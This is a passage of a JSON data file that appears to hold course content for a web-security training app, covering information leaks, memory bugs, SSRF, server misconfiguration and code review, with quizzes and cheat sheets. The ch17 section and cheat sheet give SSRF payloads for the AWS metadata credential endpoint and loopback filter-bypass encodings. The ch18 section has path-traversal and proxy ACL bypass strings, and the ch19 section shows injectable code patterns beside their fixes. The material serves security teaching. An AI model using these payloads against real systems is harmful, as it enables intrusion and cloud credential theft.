        "title": "Custom Automation & Fuzzing Tools",
        "subtopics": [
          "Uses for Customized Automation"
        ]
      },
      {
        "title": "Enumerating Valid Identifiers",
        "subtopics": [
          "The Basic Approach",
          "Detecting Hits",
          "Scripting the Attack",
          "JAttack"
        ]
      },
      {
        "title": "Custom Automation & Fuzzing Tools (Intruder)",
        "subtopics": [
          "Harvesting Useful Data",
          "Fuzzing for Common Vulnerabilities",
          "Putting It All Together: Burp Intruder"
        ]
      },
      {
        "title": "Barriers to Automation",
        "subtopics": [
          "Session-Handling Mechanisms",
          "CAPTCHA Controls"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ]
  },
  {
    "id": "ch15",
    "number": 15,
    "title": "Chapter 15: Exploiting Information Disclosure",
    "subtitle": "Error Messages, Stack Traces & Public Reconnaissance",
    "icon": "info",
    "category": "Information Disclosure",
    "readingTime": "20 min",
    "overview": "Examine how subtle information leaks reveal critical backend implementation details. Uncover stack traces, SQL debug logs, framework version banners, source code repository leaks (.git), and inference timing channels.",
    "sections": [
      {
        "id": "ch15-info-leaks",
        "title": "High-Impact Information Disclosure Sources",
        "content": "\n### Where Sensitive Secrets Accidentally Leak\n| Leak Source | Example Exposed Path / Signal | Impact |\n|:---|:---|:---|\n| **Exposed `.git/` folder** | `/.git/HEAD`, `/.git/config` | Full source code + commit history + hardcoded keys |\n| **Environment / Config backups** | `/.env`, `/config.php.bak`, `/.DS_Store` | DB passwords, JWT secrets, cloud API keys |\n| **Verbose Stack Traces** | HTTP `500` with Python/Java/PHP trace | Internal file paths, ORM queries, library versions |\n| **Source Maps in Production** | `/static/app.js.map` | Unminified frontend code, hidden API routes, comments |\n| **Debug / Health Endpoints** | `/actuator/env`, `/phpinfo.php`, `/metrics` | Environment variables, internal IPs, memory dumps |\n| **Server / Framework Headers** | `Server: Apache/2.4.49`, `X-Powered-By: PHP/8.1` | Fast CVE targeting |\n\n### Real-World Audit Command (Safe Read-Only Check)\n```bash\n# Inspect response headers without modifying anything\ncurl -sI http://127.0.0.1:8080/\n```\n\n### Prevention & Hardening\n* Deny all dotfiles (`.git`, `.env`, `.htaccess`) at the web server layer (`location ~ /\\. { deny all; }`).\n* Turn off debug mode (`DEBUG=False`, `display_errors=Off`) and strip `.map` source maps from production builds.\n* Return generic error pages with a random correlation ID; log full stack traces internally.\n",
        "keyTakeaways": [
          "A single exposed `.env` or `.git/` directory turns a 'Low' info leak into full server compromise.",
          "Always check production JS bundles and `.map` files for hidden endpoints and forgotten secrets."
        ]
      },
      {
        "id": "ch15-error-oracle",
        "title": "Error Messages as Attack Oracles",
        "content": "\n### Turning Tiny Differences into Intelligence\nAttackers rarely need a huge banner error \u2014 even subtle differences leak truth:\n* **SQL errors**: Reveal DB engine (`SQLite`, `MySQL`, `PostgreSQL`) and column counts.\n* **Padding / crypto errors**: Distinct decryption error vs. invalid data error enables padding oracle attacks.\n* **User/Email existence**: \"Email already registered\" vs \"Verification email sent\" enables account enumeration.\n* **Redirect/Timing**: `10ms` vs `250ms` reveals whether a user exists (practice this in **Live Labs \u2192 Lab 5**!).\n\n### Remediation\n* Standardize error messages, HTTP status codes, and response timing across sensitive branches.\n* Monitor `404`/`500` error spikes to detect active reconnaissance early.\n",
        "keyTakeaways": [
          "Uniform errors + constant timing close side-channel enumeration leaks.",
          "Try **Live Labs \u2192 Lab 5: Auth Enumeration** to experience both verbose and timing leaks firsthand."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch15-1",
        "question": "What critical security flaw occurs when an application deploys with its `.git` folder exposed to the public web?",
        "options": [
          "The server shuts down automatically.",
          "Attackers can download the entire source code repository, past commit history, and hidden configuration secrets using automated git dumping tools.",
          "The domain name expires.",
          "Users can no longer log in."
        ],
        "correctIndex": 1,
        "explanation": "If the .git directory is accessible over HTTP, attackers can fetch objects and indexes to rebuild the full codebase, uncovering hardcoded credentials, logic flaws, and database passwords.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch15-2",
        "question": "How should production web applications handle unhandled exceptions and server errors?",
        "options": [
          "Print the full database stack trace so users can contact support.",
          "Display a generic error page with a unique correlation reference ID while logging the detailed technical stack trace to an internal, secure log file.",
          "Ignore the error and keep executing instructions.",
          "Redirect the user to google.com."
        ],
        "correctIndex": 1,
        "explanation": "Generic error pages prevent leaking sensitive internals (file paths, database versions, SQL fragments) while reference IDs allow internal engineers to look up the issue in secure logs.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch15-3",
        "question": "What is an inference attack in the context of information disclosure?",
        "options": [
          "Deducing confidential information by observing subtle side-effects, such as variations in response times or page content size.",
          "Using artificial intelligence to guess passwords.",
          "Overclocking the web server CPU.",
          "Sniffing unencrypted Wi-Fi."
        ],
        "correctIndex": 0,
        "explanation": "Inference attacks derive sensitive data indirectly by measuring side channels (such as millisecond timing differences or byte length variations) without direct error messages.",
        "difficulty": "Medium"
      }
    ],
    "level": "Basic",
    "topics": [
      {
        "title": "Exploiting Error Messages",
        "subtopics": [
          "Script Error Messages",
          "Stack Traces",
          "Informative Debug Messages",
          "Server and Database Messages",
          "Using Public Information",
          "Engineering Informative Error Messages"
        ]
      },
      {
        "title": "Public Reconnaissance & Inference",
        "subtopics": [
          "Gathering Published Information",
          "Using Inference"
        ]
      },
      {
        "title": "Preventing Information Leakage",
        "subtopics": [
          "Use Generic Error Messages",
          "Protect Sensitive Information",
          "Minimize Client-Side Information Leakage"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ]
  },
  {
    "id": "ch16",
    "number": 16,
    "title": "Chapter 16: Attacking Native Compiled Applications",
    "subtitle": "Memory Corruption, Buffer Overflows & Format Strings",
    "icon": "shield-minus",
    "category": "Native Code & Architecture",
    "readingTime": "25 min",
    "overview": "Understand how memory corruption vulnerabilities in native compiled server components (C/C++, legacy modules, custom CGI, image processing libraries) impact web applications: stack/heap overflows, off-by-one errors, integer overflows, and format strings.",
    "sections": [
      {
        "id": "ch16-memory-classes",
        "title": "Native Memory Bugs Behind Web Runtimes (C / C++ / PHP / Nginx)",
        "content": "\n### Why Web Hackers Still Care About Memory Safety\nWeb apps sit on top of native C/C++ engines (PHP, Apache, Nginx, OpenSSL, ImageMagick, libxml2). Remember the recent 2026 PHP CVEs in Module 23 \u2014 they were **memory corruption** bugs!\n\n| Vulnerability Class | Simple Root Cause | Real-World Consequence |\n|:---|:---|:---|\n| **Stack Buffer Overflow** | Copying unbounded input into fixed-size stack buffer | Overwrites return address \u2192 crash or control-flow hijack |\n| **Heap Overflow / UAF** | Writing past heap chunk or using memory after `free()` | Corrupts object pointers/vtables \u2192 RCE (e.g. PHP session UAF) |\n| **Format String Bug** | Passing user input as format (`printf(user_input)`) | Leaks stack memory (`%x`/`%p`) or writes memory (`%n`) |\n| **Integer Overflow / Sign Bug** | `size = count * item_size` wraps past `INT_MAX` | Allocates tiny buffer, then copies huge data \u2192 heap overflow |\n\n### Modern Compiler & OS Defenses\n* **ASLR** (randomizes memory addresses), **DEP/NX** (marks stack non-executable), **Stack Canaries** (detects overflow before `ret`), **PIE**, and **RELRO**.\n* **Best Fix**: Write memory-safe languages where feasible (Rust, Go, managed runtimes) or fuzz C/C++ parsers continuously with ASan/libFuzzer.\n",
        "keyTakeaways": [
          "Even if your Python/PHP app code is clean, a memory bug inside ImageMagick, OpenSSL, or PHP core compromises the host.",
          "ASLR + NX + Stack Canaries raise exploitation difficulty, but patching the underlying bug is the only real fix."
        ]
      },
      {
        "id": "ch16-audit-patterns",
        "title": "Spotting Dangerous Native Calls & Unsafe Parsers",
        "content": "\n### High-Risk C Functions to Flag in Reviews\n```c\n// DANGEROUS: no bounds checking!\nstrcpy(dst, src);   // use strlcpy / snprintf\nsprintf(buf, fmt);  // use snprintf(buf, sizeof(buf), \"%s\", src)\ngets(buf);          // removed in C11 \u2014 never use!\nprintf(user_str);   // ALWAYS printf(\"%s\", user_str)\n```\n### Parser Attack Surface in Web Apps\n* Image processing uploads (ImageMagick, libwebp, Ghostscript)\n* PDF/Office conversion libraries\n* Compression/archive parsers (`zlib`, `tar`)\n* **Defense**: Process untrusted media files inside isolated, non-privileged sandboxes/containers with strict CPU, memory, and seccomp limits!\n",
        "keyTakeaways": [
          "Always isolate native media/PDF/image converters in sandboxed workers with minimal permissions.",
          "Replace unbounded C string functions (`strcpy`, `sprintf`, `gets`) with bounds-checked equivalents."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch16-1",
        "question": "What is the primary danger of a stack buffer overflow vulnerability in a native web server component?",
        "options": [
          "It changes the website CSS color scheme.",
          "An attacker can overwrite the saved return address (EIP/RIP) on the stack to hijack control flow and achieve arbitrary remote code execution.",
          "It causes the web browser to crash.",
          "It invalidates the user's session cookie."
        ],
        "correctIndex": 1,
        "explanation": "By corrupting the stack frame and overwriting the saved instruction pointer, an attacker can redirect execution to injected shellcode or ROP gadgets, gaining full command execution on the host.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch16-2",
        "question": "Which format specifier in a format string vulnerability allows an attacker to write data to a memory location?",
        "options": [
          "`%s`",
          "`%d`",
          "`%x`",
          "`%n`"
        ],
        "correctIndex": 3,
        "explanation": "The `%n` format specifier writes the number of characters printed so far into the memory address pointed to by the corresponding argument, enabling arbitrary memory writes.",
        "difficulty": "Hard"
      },
      {
        "id": "q-ch16-3",
        "question": "What modern compiler mitigation detects stack buffer corruption before a function returns?",
        "options": [
          "Stack Canaries (Stack Protectors)",
          "Virtual Private Networks (VPN)",
          "Base64 encoding",
          "HTML5 DOCTYPE"
        ],
        "correctIndex": 0,
        "explanation": "Stack canaries place a secret random value on the stack before local variables. If an overflow occurs, the canary value is modified, prompting the runtime to terminate the process before execution is hijacked.",
        "difficulty": "Medium"
      }
    ],
    "level": "Advanced",
    "topics": [
      {
        "title": "Buffer Overflow Vulnerabilities",
        "subtopics": [
          "Stack Overflows",
          "Heap Overflows",
          "\"Off-by-One\" Vulnerabilities",
          "Detecting Buffer Overflow Vulnerabilities"
        ]
      },
      {
        "title": "Integer Vulnerabilities",
        "subtopics": [
          "Integer Overflows",
          "Signedness Errors",
          "Detecting Integer Vulnerabilities"
        ]
      },
      {
        "title": "Format String Vulnerabilities",
        "subtopics": [
          "Detecting Format String Vulnerabilities"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ]
  },
  {
    "id": "ch17",
    "number": 17,
    "title": "Chapter 17: Attacking Application Architecture",
    "subtitle": "Tiered Architectures, DMZ Bypasses & Shared Hosting",
    "icon": "layers",
    "category": "Native Code & Architecture",
    "readingTime": "20 min",
    "overview": "Analyze architectural vulnerabilities in enterprise web infrastructure: tiered DMZ boundaries, trust assumptions between front-end and back-end tiers, shared hosting tenant isolation, and cloud VPC boundary collapse.",
    "sections": [
      {
        "id": "ch17-tiers-trust",
        "title": "Multi-Tier Architectures, Trust Boundaries & Microservices",
        "content": "\n### Where Real Breaches Happen: Broken Trust Between Tiers\n```\n[ Internet ] --> [ CDN / WAF ] --> [ Reverse Proxy / API Gateway ] --> [ App Tier ] --> [ Internal Services / DB ]\n```\nEvery arrow is a **trust boundary** where assumptions break:\n* **WAF Bypass**: Attacker hits the **origin server IP directly** (discovered via historical DNS or TLS cert logs), skipping Cloudflare/WAF completely!\n* **Implicit Internal Trust**: Internal microservice trusts `X-User-Role: admin` or `X-Forwarded-For` assuming only the gateway can reach it \u2014 until SSRF hits the internal service directly!\n* **Multi-Tenant Leaks**: Shared database lacks `tenant_id` scoping on one query, leaking Company A's invoices to Company B.\n\n### Cloud & Metadata Security\n* **AWS IMDSv1** (`http://169.254.169.254/...`): Any SSRF can steal temporary IAM credentials.\n* **Fix**: Enforce **IMDSv2** (requires a `PUT` token header), strict egress firewalling, and **Zero Trust mTLS** between microservices.\n",
        "keyTakeaways": [
          "Always lock down origin servers so traffic is accepted ONLY from your CDN/load balancer.",
          "Practice internal trust & cloud metadata attacks safely in **Live Labs \u2192 Lab 7: SSRF Sandbox**!"
        ]
      },
      {
        "id": "ch17-least-priv",
        "title": "Segregation, Least Privilege & Defense-in-Depth",
        "content": "\n### Practical Architecture Checklist\n1. **Separate DB Users**: The public web app should never connect as `root` / `sa` / `postgres` superuser \u2014 remove `FILE` / `xp_cmdshell` privileges.\n2. **Scoped IAM Roles**: Each microservice gets access only to its own bucket/table, never `*` wildcard permissions.\n3. **Network Segmentation**: Databases and Redis caches sit in private subnets with zero public IPs.\n4. **Centralized Auth Context**: Verify cryptographically signed JWT/session tokens inside services \u2014 never trust plain headers (`x-middleware-subrequest`, `X-User-Id`).\n",
        "keyTakeaways": [
          "Least privilege turns a catastrophic RCE or SQLi into a contained, low-blast-radius incident.",
          "Defense-in-depth assumes every outer layer (WAF, gateway, middleware) will eventually be bypassed."
        ]
      },
      {
        "id": "ch17-ssrf-deep-dive",
        "title": "SSRF Mastery: Cloud Metadata & Filter Bypasses (Decimal, IPv6, @ Parser)",
        "content": "\n### Server-Side Request Forgery (SSRF) Step by Step\n\nWhenever a server accepts a URL from a user (e.g., to fetch an avatar, preview a link, or import a webhook), attackers redirect the server's HTTP client toward internal targets that outsiders cannot reach directly:\n\n#### 1. Easy Level: Loopback & AWS Cloud Metadata (IMDSv1)\n* **Internal Admin Panels**: Fetching `http://127.0.0.1/admin` makes the server request itself (`localhost`), exposing internal-only admin endpoints and credentials.\n* **AWS IMDSv1 Cloud Credentials**: On AWS EC2 servers using IMDSv1, fetching `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>` (for example `web-app-role`) returns temporary AWS IAM `AccessKeyId` and `SecretAccessKey` secrets!\n\n#### 2. Medium Level: Bypassing Literal `127.0.0.1` / `localhost` Blacklists\nDevelopers often block the strings `127.0.0.1` and `localhost`. Because IP parsers understand many alternative formats for `127.0.0.1`, attackers use equivalent representations:\n* **Decimal (Integer) IP**: Convert `127.0.0.1` into a single 32-bit integer: `(127 × 16777216) + 1 = 2130706433` → **`http://2130706433/admin`**!\n* **Shortened Loopback IP**: `inet_aton()` expands omitted middle zeroes automatically → **`http://127.1/admin`**.\n* **Hex / Octal**: `http://0x7f000001/admin` or `http://0177.0.0.1/admin`.\n\n#### 3. Hard Level: Strict IPv4 Blacklist Bypasses (IPv6 & URL `@` Parser Confusion)\nWhen a filter blocks IPv4 loopback encodings and `169.254.169.254`:\n1. **IPv6 Loopback**: Many IPv4-only blocklists forget IPv6! Sending **`http://[::1]/admin`** reaches localhost over IPv6.\n2. **URL Userinfo `@` Parser Confusion**: URLs allow `username@hostname`. A weak regex check might see `example.com` at the start of **`https://example.com@127.0.0.1/admin`** and approve it — while the HTTP client treats `example.com` as the username and connects to `127.0.0.1`!\n\n#### 4. Patched Level: Strict Domain Allowlist & DNS Resolution Validation\n* Safe SSRF fetching enforces an **exact domain allowlist** (for instance permitting only `https://example.com`), disables HTTP redirects to internal targets, and resolves DNS first to verify the destination IP is never loopback (`127.0.0.0/8`, `::1`), RFC1918 private, or cloud metadata (`169.254.169.254`).\n",
        "keyTakeaways": [
          "Bypass literal `127.0.0.1` checks using Decimal (`2130706433`), Short (`127.1`), IPv6 (`[::1]`), or userinfo (`https://example.com@127.0.0.1`).",
          "Always test cloud metadata endpoints (`169.254.169.254`) and enforce IMDSv2 + strict domain allowlists + post-DNS IP checks."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch17-1",
        "question": "What is the primary danger of the 'Trust Boundary Fallacy' in tiered web architectures?",
        "options": [
          "It makes the web server load pages slower.",
          "Backend tiers assume that incoming requests from the frontend DMZ proxy are already authenticated and sanitized, omitting their own security checks.",
          "It causes SSL certificates to expire prematurely.",
          "It prevents databases from using relational schemas."
        ],
        "correctIndex": 1,
        "explanation": "When backend services assume that frontend reverse proxies have eliminated all threats, any bypass of the frontend completely exposes unhardened backend systems.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch17-2",
        "question": "In a shared hosting environment, what configuration flaw allows one malicious tenant to read another tenant's files?",
        "options": [
          "Using PHP 8 instead of PHP 7.",
          "Running all virtual host web processes under the same operating system user ID (e.g. www-data) without file permission or container isolation.",
          "Enabling gzip compression.",
          "Using MySQL instead of PostgreSQL."
        ],
        "correctIndex": 1,
        "explanation": "If all tenants run under a shared OS user, the operating system cannot enforce file permission boundaries between tenant web directories.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch17-3",
        "question": "Which architecture model states that no actor or request should be trusted by default, regardless of whether it originates inside the corporate network?",
        "options": [
          "Perimeter Defense Model",
          "Zero Trust Architecture (ZTA)",
          "Monolithic Model",
          "Client-Server Model"
        ],
        "correctIndex": 1,
        "explanation": "Zero Trust Architecture operates on the principle of 'never trust, always verify', requiring continuous authentication and authorization at every boundary.",
        "difficulty": "Easy"
      }
    ],
    "level": "Advanced",
    "labLink": {
      "lab": "ssrf",
      "label": "Launch Live SSRF Lab"
    },
    "cheatSheet": [
      {
        "title": "Loopback & Metadata",
        "probe": "http://127.0.0.1/admin",
        "payload": "http://169.254.169.254/latest/meta-data/iam/security-credentials/web-app-role",
        "defense": "Enforce AWS IMDSv2 + strict domain allowlist + private-IP egress block."
      },
      {
        "title": "IP Blacklist Bypass",
        "probe": "127.0.0.1 / localhost blocked",
        "payload": "http://2130706433/admin or http://127.1/admin",
        "defense": "Parse URLs safely and resolve DNS to canonical IP before validating ranges."
      },
      {
        "title": "IPv6 & '@' Parser Trick",
        "probe": "Strict IPv4 filter active",
        "payload": "http://[::1]/admin or https://example.com@127.0.0.1/admin",
        "defense": "Block IPv6 loopback (::1), disable URL userinfo, and reject redirects."
      }
    ],
    "topics": [
      {
        "title": "Tiered Architectures",
        "subtopics": [
          "Attacking Tiered Architectures",
          "Securing Tiered Architectures"
        ]
      },
      {
        "title": "Shared Hosting and Application Service Providers",
        "subtopics": [
          "Virtual Hosting",
          "Shared Application Services",
          "Attacking Shared Environments",
          "Securing Shared Environments"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ]
  },
  {
    "id": "ch18",
    "number": 18,
    "title": "Chapter 18: Attacking the Application Server",
    "subtitle": "Server Misconfigurations, Default Portals & WAF Bypasses",
    "icon": "server",
    "category": "Native Code & Architecture",
    "readingTime": "25 min",
    "overview": "Audit web and application server infrastructure: default credentials, administrative consoles (Tomcat Manager, WebLogic), directory indexing, dangerous HTTP methods (PUT/DELETE), reverse proxy misconfigurations, and Web Application Firewall (WAF) evasions.",
    "sections": [
      {
        "id": "ch18-app-servers",
        "title": "Attacking Application Servers & Reverse Proxy Normalization",
        "content": "\n### 1. Proxy vs. Backend Path Normalization Desync\nWhen Nginx sits in front of Tomcat, Gunicorn, Node, or PHP, tiny differences in URL parsing break ACLs!\n```\nProxy rule:   Deny requests starting with /admin\nClient sends: /static/../admin/panel    OR   /admin;/panel   OR   /%61dmin\nProxy checks: Doesn't literally start with \"/admin\" -> FORWARDS!\nBackend sees: Normalizes to /admin/panel -> ALLOWS ACCESS!\n```\n* **Classic Example**: Nginx `alias` missing a trailing slash (`/static` \u2192 `/var/www/static/`) allows `/static../etc/passwd`!\n\n### 2. Dangerous HTTP Methods & Default Consoles\n* **`PUT` / `DELETE`**: May allow uploading webshells or deleting files if WebDAV/handlers are enabled.\n* **`TRACE`**: Historically enables Cross-Site Tracing (XST) echoing headers/cookies.\n* **Default Admin Consoles**: Tomcat Manager (`/manager/html`), Jenkins, phpMyAdmin, Spring Actuator, or default credentials (`admin:admin`).\n",
        "keyTakeaways": [
          "Always normalize URLs at a single canonical layer and block `..`, semicolons (`;`), and encoded slashes consistently.",
          "Disable unused HTTP methods (`PUT`, `DELETE`, `TRACE`) and restrict admin consoles to VPN/internal networks."
        ]
      },
      {
        "id": "ch18-hardening",
        "title": "Server Hardening Checklist (Nginx / Apache / Docker)",
        "content": "\n### Quick Hardening Wins\n1. **Run Non-Root**: Container & app worker processes must run as an unprivileged user (`USER appuser`).\n2. **Nginx Trailing Slash Hygiene**: Always match trailing slashes on `location` and `alias` directives.\n3. **Strip Internal Headers at Perimeter**: Clear client-supplied `X-Forwarded-For` / `x-middleware-subrequest` / `X-Original-URL` before forwarding internally.\n4. **Disable Directory Listing**: `autoindex off;` (Nginx), `Options -Indexes` (Apache).\n5. **Security Headers Baseline**:\n```http\nStrict-Transport-Security: max-age=31536000; includeSubDomains\nX-Content-Type-Options: nosniff\nX-Frame-Options: DENY\nReferrer-Policy: strict-origin-when-cross-origin\n```\n",
        "keyTakeaways": [
          "Containerizing as non-root + stripping untrusted edge headers eliminates whole classes of server takeovers.",
          "Audit every `alias`, `proxy_pass`, and default admin endpoint during deployment."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch18-1",
        "question": "What is the primary danger of leaving the HTTP PUT method enabled and unauthenticated on a web server?",
        "options": [
          "It causes the web server to run out of memory.",
          "An attacker can upload a web shell or arbitrary executable script directly to the web root, achieving remote code execution.",
          "It changes the server's time zone.",
          "It revokes all SSL certificates."
        ],
        "correctIndex": 1,
        "explanation": "If HTTP PUT is unauthenticated, an attacker can upload arbitrary files (such as a PHP or JSP webshell) directly to the web directory and execute them.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch18-2",
        "question": "What attack technique uses the HTTP TRACE method to bypass cookie HttpOnly protections?",
        "options": [
          "Cross-Site Tracing (XST)",
          "SQL Injection",
          "Local File Inclusion",
          "HTTP Request Smuggling"
        ],
        "correctIndex": 0,
        "explanation": "Cross-Site Tracing (XST) combines XSS with an HTTP TRACE request. The server echoes back the client's request headers (including HttpOnly cookies) in the response body, which JavaScript can then read.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch18-3",
        "question": "How can 'Chunked Transfer Encoding' sometimes bypass a Web Application Firewall (WAF)?",
        "options": [
          "It encrypts the payload using AES-256.",
          "It breaks the attack payload across multiple small chunks, preventing simple WAF pattern matchers from detecting the full signature unless the WAF fully reassembles the stream.",
          "It changes the destination IP address.",
          "It forces the browser to use HTTP/3."
        ],
        "correctIndex": 1,
        "explanation": "By splitting malicious keywords across chunk boundaries (e.g. 'UN' in chunk 1, 'ION' in chunk 2), naive WAFs that inspect streaming chunks independently fail to identify the complete attack payload.",
        "difficulty": "Hard"
      }
    ],
    "level": "Advanced",
    "topics": [
      {
        "title": "Vulnerable Server Configuration",
        "subtopics": [
          "Default Credentials",
          "Default Content",
          "Directory Listings",
          "WebDAV Methods",
          "The Application Server as a Proxy",
          "Misconfigured Virtual Hosting",
          "Securing Web Server Configuration"
        ]
      },
      {
        "title": "Vulnerable Server Software",
        "subtopics": [
          "Application Framework Flaws",
          "Memory Management Vulnerabilities",
          "Encoding and Canonicalization",
          "Finding Web Server Flaws",
          "Securing Web Server Software"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Web Application Firewalls",
          "Summary",
          "Questions"
        ]
      }
    ]
  },
  {
    "id": "ch19",
    "number": 19,
    "title": "Chapter 19: Finding Vulnerabilities in Source Code",
    "subtitle": "Static Code Review, Sources, Sinks & Language Pitfalls",
    "icon": "file-code",
    "category": "Code Review & Tooling",
    "readingTime": "30 min",
    "overview": "Master white-box source code review methodology. Understand Sources (tainted user input) and Sinks (dangerous execution points) across Java, ASP.NET, PHP, and Python. Spot common vulnerability signatures and hidden backdoors.",
    "sections": [
      {
        "id": "ch19-taint-analysis",
        "title": "Static Source Code Review: Source-to-Sink Taint Analysis",
        "content": "\n### The Core Formula of Security Code Review\nEvery injection or access-control bug is a broken path from an untrusted **Source** to a dangerous **Sink** without proper **Sanitization / Validation / Authz**:\n```\n[ Source (Untrusted Input) ]  --->  [ Missing / Weak Guard ]  --->  [ Dangerous Sink (Execution) ]\n```\n\n| Language | Common Sources | High-Risk Sinks |\n|:---|:---|:---|\n| **Python** | `request.args`, `request.json`, `request.headers` | `eval()`, `exec()`, `pickle.loads()`, `os.system()`, `subprocess(..., shell=True)`, `f\"SELECT {x}\"` |\n| **JavaScript / Node** | `req.query`, `req.body`, `location.hash`, `window.name` | `innerHTML`, `outerHTML`, `eval()`, `Function()`, `dangerouslySetInnerHTML`, `child_process.exec()` |\n| **PHP** | `$_GET`, `$_POST`, `$_COOKIE`, `$_SERVER['HTTP_*']` | `eval()`, `system()`, `include($x)`, `unserialize()`, `mysql_query(\"...\" . $x)` |\n| **Java** | `getParameter()`, `getHeader()`, `@RequestBody` | `Statement.executeQuery()`, `Runtime.exec()`, `ObjectInputStream.readObject()`, SpEL |\n\n### 4-Step Fast Audit Strategy\n1. **Start from Sinks** (grep for `eval`, `exec`, `innerHTML`, `SELECT`, `unserialize`).\n2. **Trace backwards** to verify whether an attacker can influence the value.\n3. **Check Auth/Authz middleware** on every route handler (look for missing ownership checks!).\n4. **Verify config files** (`DEBUG`, CORS, cookie flags, hardcoded secrets, lockfiles).\n",
        "keyTakeaways": [
          "Trace backwards from dangerous sinks \u2014 it is 10x faster than reading an entire codebase line by line.",
          "Always pair manual code review with SAST (Semgrep, CodeQL) and dependency scanning (SCA)."
        ]
      },
      {
        "id": "ch19-secure-diffs",
        "title": "Side-by-Side Vulnerable vs. Fixed Patterns",
        "content": "\n```python\n# 1. Command Injection\nos.system(f\"ping -c 1 {host}\")                                # VULNERABLE\nsubprocess.run([\"ping\", \"-c\", \"1\", host], shell=False)        # SECURE (argv list)\n\n# 2. Unsafe Deserialization\nobj = pickle.loads(user_bytes)                                # VULNERABLE (RCE)\nobj = json.loads(user_text)                                   # SECURE (data only)\n\n# 3. Path Traversal (missing slash bug!)\nassert real.startswith(\"/var/www/uploads\")                    # VULNERABLE (/uploads_secret)\nassert os.path.commonpath([base, real]) == base               # SECURE\n\n# 4. SSRF / Open File\nurllib.request.urlopen(user_url)                              # VULNERABLE\n# Allowlist hostnames + block private/link-local IPs + disable redirects to internal ranges\n```\n",
        "keyTakeaways": [
          "Memorize the 4 high-impact sink replacements: `?` placeholders, `shell=False` argv arrays, `json.loads`, and `commonpath`."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch19-1",
        "question": "In static code analysis, what is the definition of a 'Sink'?",
        "options": [
          "The database connection pool.",
          "An entry point where user data enters the application (e.g. `$_GET`).",
          "A dangerous function or method call where tainted user data can trigger security vulnerabilities (e.g. `exec()` or `executeQuery()`).",
          "The trash folder on the developer's workstation."
        ],
        "correctIndex": 2,
        "explanation": "In taint analysis, a Sink is the terminal function or API that executes operations (like database queries, command execution, or DOM writes). If tainted input reaches a sink unvalidated, a vulnerability exists.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch19-2",
        "question": "Why is the use of `pickle.loads()` on user-supplied cookies in Python considered a critical security vulnerability?",
        "options": [
          "Pickle cookies take up too much memory.",
          "Python's pickle module allows serialized objects to define `__reduce__` methods that execute arbitrary OS commands upon deserialization.",
          "Pickle is incompatible with Python 3.",
          "Pickle only works on local files."
        ],
        "correctIndex": 1,
        "explanation": "Python's pickle format is inherently unsafe for untrusted input. An attacker can craft a serialized payload with an arbitrary callable in `__reduce__` to achieve immediate Remote Code Execution.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch19-3",
        "question": "What is the security risk of `render_template_string(\"Hello \" + request.args.get('name'))` in Flask / Jinja2?",
        "options": [
          "SQL Injection",
          "Server-Side Template Injection (SSTI) leading to remote code execution",
          "Path Traversal",
          "Clickjacking"
        ],
        "correctIndex": 1,
        "explanation": "Concatenating user input directly into template syntax invokes the template compiler on user-controlled text, enabling SSTI where the attacker can execute arbitrary Python commands via template expressions.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch19-code-1",
        "question": "During a Python source code audit, which combination represents an immediate Remote Code Execution (RCE) sink if reachable by untrusted user input?",
        "options": [
          "`json.loads()` and `html.escape()`",
          "`pickle.loads()`, `eval()`, and `subprocess.Popen(cmd, shell=True)`",
          "`sqlite3` parameterized `?` queries",
          "`os.path.basename()` and `re.escape()`"
        ],
        "correctIndex": 1,
        "explanation": "`pickle.loads` deserializes arbitrary objects via `__reduce__`, `eval` executes Python code, and `shell=True` invokes a command shell vulnerable to injection.",
        "difficulty": "Medium"
      }
    ],
    "level": "Advanced",
    "topics": [
      {
        "title": "Approaches to Code Review",
        "subtopics": [
          "Black-Box Versus White-Box Testing",
          "Code Review Methodology"
        ]
      },
      {
        "title": "Signatures of Common Vulnerabilities",
        "subtopics": [
          "Cross-Site Scripting",
          "SQL Injection",
          "Path Traversal",
          "Arbitrary Redirection",
          "OS Command Injection",
          "Backdoor Passwords",
          "Native Software Bugs",
          "Source Code Comments"
        ]
      },
      {
        "title": "The Java Platform",
        "subtopics": [
          "Identifying User-Supplied Data",
          "Session Interaction",
          "Potentially Dangerous APIs",
          "Configuring the Java Environment"
        ]
      },
      {
        "title": "ASP.NET",
        "subtopics": [
          "Identifying User-Supplied Data",
          "Session Interaction",
          "Potentially Dangerous APIs",
          "Configuring the ASP.NET Environment"
        ]
      },
      {
        "title": "PHP",
        "subtopics": [
          "Identifying User-Supplied Data",
          "Session Interaction",
          "Potentially Dangerous APIs",
          "Configuring the PHP Environment"
        ]
      },
      {
        "title": "Perl",
        "subtopics": [
          "Identifying User-Supplied Data",
          "Session Interaction",
          "Potentially Dangerous APIs",
          "Configuring the Perl Environment"
        ]
      },
      {
        "title": "Code Review & Browsing Tools",
        "subtopics": [
          "JavaScript"
        ]
      },
      {
        "title": "Database Code Components",
        "subtopics": [
          "SQL Injection",
          "Calls to Dangerous Functions"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Tools for Code Browsing",
          "Summary",
          "Questions"
        ]
      }
    ],
    "cheatSheet": [
      {
        "title": "JS XSS Sinks",
        "probe": "innerHTML, outerHTML, dangerouslySetInnerHTML",
